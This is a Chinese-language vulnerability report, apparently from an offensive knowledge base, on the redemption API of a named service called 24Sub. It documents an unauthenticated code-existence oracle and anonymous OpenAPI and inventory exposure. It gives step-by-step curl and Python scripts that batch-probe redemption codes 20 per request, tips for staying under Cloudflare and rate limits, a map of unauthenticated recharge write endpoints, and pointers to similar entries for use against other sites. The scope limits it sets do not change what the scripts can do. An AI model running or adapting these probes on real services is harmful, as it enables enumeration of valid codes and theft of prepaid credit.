# 24Sub 兑换 API 零鉴权 CDK 存在性 oracle + 匿名 OpenAPI 契约泄露

## 0. 结论与适用面

- 产品形态：自研「充值/兑换」API 族 `/api/v1/redeem/*`，OpenAPI 3.1.0，`api_version=1.4`，Cloudflare 前置。
- 缺陷：`POST /api/v1/redeem/verify` 与 `/verify/batch` **零 Cookie、零 Authorization、零 X-API-Key、零验证码**即可调用；服务端以「格式非法」vs「兑换码不存在」两条可区分文案回答，**批量接口单请求 20 条且逐条独立判定、不整批拒绝，并回 200 而非 4xx**。
- 同时 `GET /api/v1/redeem/openapi`、`/meta`、`/inventory` 全部匿名可读：契约（10.5KB）、鉴权口径、套餐结构、实时库存状态零成本暴露。
- 后果：把「必须持有兑换码才能进入」的资金下发入口，降级为**可批量探测的匿名面**，并给出 `POST /api/v1/redeem/direct`（提交充值/补资料）的完整 payload 契约，形成「CDK 枚举 → 直充下发」的前置链。
- 定级 high 而非 critical：oracle 本身不吐兑换凭证内容与用户数据（本轮未取得任何真实 CDK），也未实际调用 direct/attempts 等写面。

## 1. 前置条件

1. 目标公网可达，只要有 HTTP 客户端。
2. 零账号、零 Cookie、零 Authorization、零 X-API-Key、零验证码。
3. 串行，间隔 ≥2s；单请求批量 ≤20 条（>20 直接 400）。
4. **红线**：只投自造的不存在码（如 `Z`+7 位数字、`AAAAAAAA`、`@@@bad`）；不提交真实 CDK、不建单、不写库、不枚举真实凭证。

## 2. 五步复现

```bash
H=https://<host>; J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 匿名取契约（主暴露面）
curl -sk -A "$UA" "$H/api/v1/redeem/openapi" -o openapi.json -w '%{http_code} %{size_download}\n'
#   期望 200 / ~10528B / openapi: 3.1.0 / title: "<Brand> Recharge API"
#   9 条 path 全部不带 security 字段；securitySchemes 仅 ApiKeyAuth/BearerAuth 且注明"后台开启后才必填"

# ② 自述鉴权口径 + 实时库存
curl -sk -A "$UA" "$H/api/v1/redeem/meta"
#   期望 200：authentication="redeem_code"、authentication_headers=[]、
#            anonymous_captcha_required=false、batch_requires_api_key=false、
#            inventory.status="in_stock"、scope="shared_all_plans"
curl -sk -A "$UA" "$H/api/v1/redeem/inventory"
#   期望 200：{"inventory":{"status":"in_stock","available":true,"label":"...","scope":"shared_all_plans"},"updated_at":"..."}

# ③ 分支一：格式非法（证明请求确实进了兑换码校验链）
curl -sk -A "$UA" -X POST "$H/api/v1/redeem/verify" -H "$J" --data '{"redeemCode":"@@@bad"}' -w '\n%{http_code} %{size_download}\n'
#   期望 400 {"code":40000,"message":"兑换码仅支持英文字母、数字、短横线和下划线，最多 128 位，请完整复制"}

# ④ 分支二：格式合法但库中不存在（与③文案可区分 = 单条 oracle 成立）
curl -sk -A "$UA" -X POST "$H/api/v1/redeem/verify" -H "$J" --data '{"redeemCode":"Z0000000"}' -w '\n%{http_code} %{size_download}\n'
#   期望 400 {"code":40000,"message":"兑换码不存在"}

# ⑤ 批量：单请求 20 条，逐条独立判定、整体 200
python3 - <<'PY'
import json,urllib.request
H,UA="https://<host>","Mozilla/5.0 ... Chrome/131.0.0.0"
codes=["Z%07d"%i for i in range(20)]          # 20 条自造码，勿用真实码
req=urllib.request.Request(H+"/api/v1/redeem/verify/batch",
    data=json.dumps({"redeemCodes":codes}).encode(),
    headers={"Content-Type":"application/json","User-Agent":UA})
print(urllib.request.urlopen(req,timeout=30).read().decode())
#   期望 200 {"code":0,"message":"success","data":{"requested":20,"succeeded":0,"failed":20,
#               "results":[{"index":i,"ok":false,"error":{"code":"LOOKUP_FAILED","message":"..."}}, ... 20 项]}}
#   50 条 → 400 {"code":40000,"message":"每次最多查询 20 个兑换码"}（硬上限）
PY
```

## 3. 判据表

| 观察 | 判定 |
|---|---|
| openapi 200 + 9 条 path 全无 `security` 字段 | 契约匿名泄露成立 |
| `/meta` 回 `anonymous_captcha_required:false` + `batch_requires_api_key:false` | 服务端自述无验证码、批量不需 key |
| `/inventory` 200 且 `available:true` | 实时库存旁路可读（资金下发链路的下游指标） |
| `@@@bad` → 「格式…最多 128 位」 | 分支一：格式门（证明走到业务校验） |
| `Z0000000` → 「兑换码不存在」 | 分支二：存在性门 ⇒ 两条文案可区分即 oracle |
| batch 20 条 → **200** + `results[]` 逐条 error | 逐条判定、不整批拒绝，风控特征弱 |
| batch 21/50/100 条 → 400「每次最多查询 20 个」 | 硬上限确认，分批是唯一扩展方式 |
| verify 返回 200 且 `ok:true` | **真命中真实 CDK** —— 立即停止，不要继续枚举 |

## 4. 危险面与边界（写清楚以免被当成"只是信息泄露"）

- 同族 9 个端点全部无 `security` 字段，其中写面包括：
  - `POST /api/v1/redeem/direct` 提交充值或补资料
  - `POST /api/v1/redeem/session/validate` 预检会话并返回账号摘要
  - `POST /api/v1/redeem/status`、`/status/batch`、`/attempts` 查询充值状态与尝试链
- 本条**只验证**了 verify/verify/batch、openapi、meta、inventory；**未调用** direct / attempts / status/batch / session/validate，因此不能主张已实际打开发货或直充。
- 常见误判：把 `/api/v1/redeem/status` 的 405 当成"接口不存在"——那是路径真实存在但只收 POST。
- 字段名坑：单条是 `redeemCode`（单数），批量是 `redeemCodes`（复数）；写错字段名会落到「格式」分支而不是「不存在」分支，容易误判为 oracle 失效。

## 5. 失败时的常见原因（按概率排序）

1. **字段名写错**（`code` 而非 `redeemCode`）：恒回格式文案，看不到"不存在"分支，误判 oracle 不成立。
2. **批量超 20 条**：直接 400「每次最多查询 20 个兑换码」，被误读为"接口有防护"——其实 20 条/请求仍然成立。
3. **把 400 当失败**：单条 verify 命中/未命中都是 400，必须**读 message 文案**，只看状态码会全判阴。
4. **走会改写 body 的 mitm 代理**：中文文案与体积判据会失真；先打 `/meta` 确认 `api_version=1.4` 能正常返回。
5. **用并发提速**：本类目标靠 CF 边缘 + 应用限流，并发容易触发挑战；串行 ≥2s 反而更稳。

## 6. 同族对照（打别的站时先看这几条，别重造）

- 同族更宽版本：`bitiantian-redeem-cdk-verify-batch-existence-oracle-unauth`（kb#27695）——`/api/redeem/{verify,verify-cdk,lookup,ios/info-batch}` 两态差分，单请求 **50~100 枚**。
- 同族写面：`自研卡密兑换站未授权批量查询接口-api-v1-cdk-batch-20-张-请求-响应含套餐-订单`（kb#24）——`/api/v1/cdk/batch` 20 张/请求且响应含套餐/订单。
- 同目标的另一族端点：`24sub.com-未授权双-oracle-api-public-orders-session-订单存在性判定-优...`（kb#27646）——`/api/public/orders/session` 订单存在性 + 优惠券有效性。
- 系统性结论：兑换/订单域常出现「验证码闸门只保护部分入口」，同一站不同前缀的闸门口径需逐条实测，不要因一个前缀有闸门就假定全部有。